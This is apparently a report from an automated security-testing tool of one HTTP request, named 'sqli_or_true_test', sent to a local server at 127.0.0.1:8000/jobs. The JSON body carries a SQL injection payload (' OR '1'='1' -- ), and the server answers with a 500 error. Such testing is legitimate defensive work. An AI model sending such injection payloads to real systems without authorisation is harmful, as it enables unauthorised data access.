# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: sqli_or_true_test
- **Call ID**: 3EQbMJtrl96eLdEKggKRUdqoeAj

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "'' OR ''1''=''1'' -- "}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (258 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 32

{"job_type": "' OR '1'='1' -- "}
[info] remote 127.0.0.1:8000 is open
[info] dns: 283ns, connect: 388.203µs, server: 3.721703ms, total: 4.373123ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 21)
[info] request packet [size:258] saved to /home/djx/yakit-projects/temp/http-request-3057342020.txt
[info] response packet [size:174] saved to /home/djx/yakit-projects/temp/http-response-4231200025.txt
[info] response packet (174 bytes):
HTTP/1.1 500 Internal Server Error
date: Sat, 30 May 2026 04:01:29 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error
``````````

## STDERR

(empty)
